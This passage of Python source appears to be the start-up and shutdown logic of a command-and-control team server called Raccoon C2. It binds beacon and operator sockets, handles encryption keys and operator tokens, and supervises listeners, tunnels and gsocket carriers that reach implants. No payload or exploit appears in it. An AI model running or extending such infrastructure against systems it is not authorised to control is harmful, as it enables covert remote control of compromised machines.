    which is indistinguishable from a wrong secret, a relay that is
    unreachable and an implant that is simply off.

    The secret store is opened here too, so that a store which another
    user can read is refused at start-up rather than at the first start
    an operator presses. Every secret in it is a dialable path to an
    implant's carrier.
    """
    if not args.config:
        return None

    import yaml

    from software.c2.gsocket.config import load_carriers
    from software.c2.gsocket.secrets import SecretStore, secretstore_path
    from software.c2.gsocket.supervisor import CarrierSupervisor

    try:
        with open(args.config) as handle:
            config = yaml.safe_load(handle) or {}
    except (OSError, yaml.YAMLError) as exc:
        parser.error("could not read %s: %s" % (args.config, exc))
    try:
        specs = load_carriers(config)
    except ValueError as exc:
        parser.error("%s: %s" % (args.config, exc))
    if not specs:
        return None

    path = secretstore_path(args.data_dir)
    try:
        store = SecretStore(path)
    except (OSError, ValueError) as exc:
        parser.error(
            "%s configures %d gsocket carrier(s), and their secret store "
            "%s cannot be used: %s" % (args.config, len(specs), path, exc))
    return CarrierSupervisor(specs, store,
                             managed=not args.no_manage_listeners)


def main():
    parser = argparse.ArgumentParser(
        description="Raccoon C2 Team Server",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--host", default="0.0.0.0",
                        help="Beacon listen address (the agent socket)")
    parser.add_argument("--port", type=int, default=8443,
                        help="Beacon listen port (the agent socket)")
    parser.add_argument("--operator-host", default="127.0.0.1",
                        help="Operator GUI and API listen address "
                             "(default: loopback only)")
    parser.add_argument("--operator-port", type=int, default=8444,
                        help="Operator GUI and API listen port; equal to "
                             "--port serves both on one socket")
    parser.add_argument(
        "--key",
        help="Base64-encoded 32-byte AES-GCM key (required). Falls back to "
             "$RACCOON_KEY; the flag wins when both are set. Prefer the "
             "variable: the command line is visible to every user in ps.")
    parser.add_argument("--ssl", action="store_true", help="Enable HTTPS (self-signed)")
    parser.add_argument("--cert", help="SSL certificate file")
    parser.add_argument("--certkey", help="SSL private key file")
    parser.add_argument(
        "--token",
        help="Fixed operator token (default: random). Falls back to "
             "$RACCOON_TOKEN; the flag wins when both are set. Prefer the "
             "variable: the command line is visible to every user in ps. "
             "Either way the token is kept in <data-dir>/operator-token, "
             "and stays there after the server exits.")
    parser.add_argument(
        "--data-dir", default=str(Path.home() / ".raccoon-c2"),
        help="Data directory for state persistence",
    )
    parser.add_argument(
        "--config",
        help="raccoon.yaml to read c2.listeners, c2.tunnel_server and "
             "c2.gsocket_carrier from, so the 📡 and 🔌 panels can list, "
             "start and stop them. Without it both panels say that nothing "
             "is configured, which is what every deployment before these "
             "features should see.")
    parser.add_argument(
        "--no-manage-listeners", action="store_true",
        help="List and report on listeners, gsocket carriers and the tunnel "
             "server but refuse to start or stop them. For a team server "
             "that has no business spawning processes -- in a container, "
             "where mounting the Docker socket would hand the container its "
             "host. Both panels then disable their controls and state the "
             "reason.")
    args = parser.parse_args()
    # 0 would bind an ephemeral port that the socket policy never matches:
    # the GUI would be locked out, or beacons sent nowhere, with nothing said.
    for flag, port in (("--port", args.port), ("--operator-port", args.operator_port)):
        if not 1 <= port <= 65535:
            parser.error(f"{flag} must be a port number, 1-65535 (got {port})")

    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s [%(name)s] %(levelname)s %(message)s",
    )

    # Flag first, then the environment: the order agent/config.py uses.
    env_key = _from_environment("RACCOON_KEY")
    env_token = _from_environment("RACCOON_TOKEN")
    if args.key and args.key.strip():
        key_text, key_source = args.key, "--key"
    elif env_key:
        key_text, key_source = env_key, "RACCOON_KEY"
    else:
        key_text, key_source = None, "--key (or RACCOON_KEY)"
    try:
        key = decode_key(key_text, key_source)
    except ValueError as exc:
        refusal = str(exc)
    else:
        refusal = None
    if refusal:
        parser.error(refusal)

    crypto = ServerCrypto(key)

    operator_token = args.token or env_token or secrets.token_urlsafe(24)
    data_dir = Path(args.data_dir)
    data_dir.mkdir(parents=True, exist_ok=True)
    try:
        token_path = _write_operator_token(data_dir, operator_token)
    except OSError as exc:
        parser.error("cannot write the operator token to %s (%s)"
                     % (data_dir / _TOKEN_FILE,
                        exc.strerror or type(exc).__name__))

    _load_state(data_dir)
    _setup_file_logging(data_dir)
    proto = "https" if args.ssl else "http"
    # Equal ports mean one socket for both audiences, as before this split
    # existed: it binds --host, and the policy is left inert.
    split = args.operator_port != args.port
    operator_host = args.operator_host if split else args.host
    listeners = [(args.host, args.port)]
    if split:
        listeners.append((operator_host, args.operator_port))
    _log_event("STARTUP", "Server starting on " + ", ".join(
        f"{proto}://{host}:{port}" for host, port in listeners))

    srv_config = {
        "host": args.host,
        "port": args.port,
        "operator_host": operator_host,
        "operator_port": args.operator_port,
        "ssl": args.ssl,
        "cert": args.cert or "",
        "key_type": "explicit",
        "start_time": time.time(),
    }
    supervisor = _build_supervisor(args, parser, data_dir)
    tunnel_supervisor = _build_tunnel_supervisor(args, parser, data_dir)
    carrier_supervisor = _build_carrier_supervisor(args, parser)
    app = create_app(crypto, operator_token, data_dir, server_config=srv_config,
                     operator_port=args.operator_port if split else None,
                     listener_token=os.environ.get("RACCOON_LISTENER_TOKEN"),
                     supervisor=supervisor,
                     tunnel_supervisor=tunnel_supervisor,
                     carrier_supervisor=carrier_supervisor,
                     manage_children=not args.no_manage_listeners)

    if not split:
        network = (f"  Listen:   {proto}://{args.host}:{args.port}"
                   "  (beacons and GUI on one socket)\n")
    elif _is_loopback(operator_host):
        network = (
            f"  Beacons:  {proto}://{args.host}:{args.port}\n"
            f"  GUI:      {proto}://{operator_host}:{args.operator_port}"
            "  (loopback only)\n"
            f"  Remote:   ssh -L {args.operator_port}:{operator_host}:"
            f"{args.operator_port} <user>@<this-host>\n"
            f"            then open {proto}://localhost:{args.operator_port}\n"
        )
    else:
        network = (
            f"  Beacons:  {proto}://{args.host}:{args.port}\n"
            f"  GUI:      {proto}://{operator_host}:{args.operator_port}\n"
        )
    banner = (
        f"\n{'=' * 60}\n"
        f"  Raccoon C2 Team Server\n"
        f"{'=' * 60}\n"
        f"{network}"
        f"  Token:    in {token_path} (the GUI asks for it)\n"
        f"  Data:     {data_dir}\n"
        f"  Key:      supplied with {key_source}\n"
        f"{'=' * 60}\n"
    )
    try:
        print(banner)
    except UnicodeEncodeError:
        print(banner.encode("ascii", errors="replace").decode())

    ssl_ctx = None
    if args.ssl:
        if args.cert and args.certkey:
            ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ssl_ctx.load_cert_chain(args.cert, args.certkey)
            keylog = os.environ.get("SSLKEYLOGFILE")
            if keylog and hasattr(ssl_ctx, "keylog_filename"):
                ssl_ctx.keylog_filename = keylog
                logger.info("TLS keylog → %s", keylog)
        else:
            # Made once, so both sockets present the same certificate.
            ssl_ctx = generate_adhoc_ssl_context()
            logger.info("Using self-signed certificate (install pyopenssl: pip install pyopenssl)")

    # One app object behind every socket: the agents, tasks and loot are
    # module state, and the policy in create_app tells the sockets apart.
    servers = [make_server(host, port, app, threaded=True, ssl_context=ssl_ctx)
               for host, port in listeners]

    # The boot passes, after the sockets are bound and not before. A
    # `make_server` that cannot bind raises out of `main` with no
    # teardown -- the `try/finally` below covers `serve_forever` only --
    # so a child spawned above it was orphaned holding the
    # implant-facing port and every build's PSK in memory. Reproduced by
    # a reviewer on 2026-12-02 by holding the beacon port.
    #
    # Only the console's half, in both cases: a block in
    # `configs/raccoon.yaml` with `enabled: true` still binds nothing at
    # boot, which is what it has always done and what docs/LISTENERS.md
    # and docs/TUNNEL.md both state. Every refusal is logged and none is
    # fatal -- one port taken at boot must not keep an operator out of
    # their own team server.
    if tunnel_supervisor is not None:
        refusal = start_stored_tunnel(tunnel_supervisor,
                                      load_stored_tunnel(data_dir))
        if refusal:
            logger.warning("%s", refusal)
    if supervisor is not None:
        for refusal in start_stored_listeners(
                supervisor, load_stored_listeners(data_dir)):
            logger.warning("%s", refusal)

    for extra in servers[1:]:
        threading.Thread(target=extra.serve_forever, daemon=True).start()
    # SIGTERM, so the teardown below runs at all. It lives in a `finally`
    # after `serve_forever()`, which unwinds on Ctrl-C and **not** on a
    # signal: with no handler the interpreter dies where it stands and
    # every child survives. SIGTERM is not an edge case -- it is what
    # `systemctl stop`, `docker stop` and `pkill` send, and the listener
    # units carry `Restart=always`, so the cycle was: stop, children
    # survive holding their ports, restart, the boot pass fails on every
    # one of them, and the console reports `stopped` for sockets that are
    # serving beacons under the previous control token. Measured on
    # 2026-12-02 against a real server: pid 55085 outlived pid 55081.
    #
    # Raised rather than flagged, because the main thread is inside
    # `serve_forever` and calling `shutdown()` from the handler would
    # wait for a loop that is blocked in the handler.
    def _stop_serving(number, _frame):
        raise KeyboardInterrupt("signal %d" % number)

    signal.signal(signal.SIGTERM, _stop_serving)
    try:
        servers[0].serve_forever()
    except KeyboardInterrupt:
        # Ctrl-C or the handler above. Not an error: it is how this
        # process is asked to stop, and the teardown is the answer.
        pass
    finally:
        # The tunnel server is a child of this process and holds the
        # implant-facing port and every build's PSK in memory. Left
        # behind it would keep that port against the next start, and the
        # operator would have no panel to stop it from.
        # Read off the app, not from the local: a create on a server
        # started with neither half builds one `main` never held.
        running_tunnel = getattr(app, "raccoon_tunnel_supervisor",
                                 tunnel_supervisor)
        if running_tunnel is not None:
            running_tunnel.stop_all()
        # The carriers are children too, and a `gs-netcat` left behind
        # holds its implant's address on the relay network: the next
        # start under that secret would be paired against the orphan, so
        # an implant's check-ins would land on a process with nothing
        # behind it. Stopped after the tunnel for no reason beyond
        # reading order; they share no state.
        if carrier_supervisor is not None:
            carrier_supervisor.stop_all()
        # And the listeners, which this round taught to start by
        # themselves. Read off the app rather than from the local, because
        # a create on a server started with neither half builds one that
        # `main` never saw. An orphan here holds the port the next start
        # needs and keeps answering beacons under the old control token,
        # while the console shows `stopped` with a bind error.
        running = getattr(app, "raccoon_supervisor", supervisor)
        if running is not None:
            running.stop_all()


def _is_loopback(host: str) -> bool:
    return host == "localhost" or host == "::1" or host.startswith("127.")


if __name__ == "__main__":
    # Owner-only, before anything this process writes. The state file, the
    # database and the logs used to land at 0644 while the configuration
    # loader refused to *read* a key file looser than that -- the project
    # asked of others what it did not do itself. In the guard rather than
    # in main(): several tests call main() in this process, and a umask
    # set there would stay set for the rest of the suite.
    os.umask(0o077)
    main()
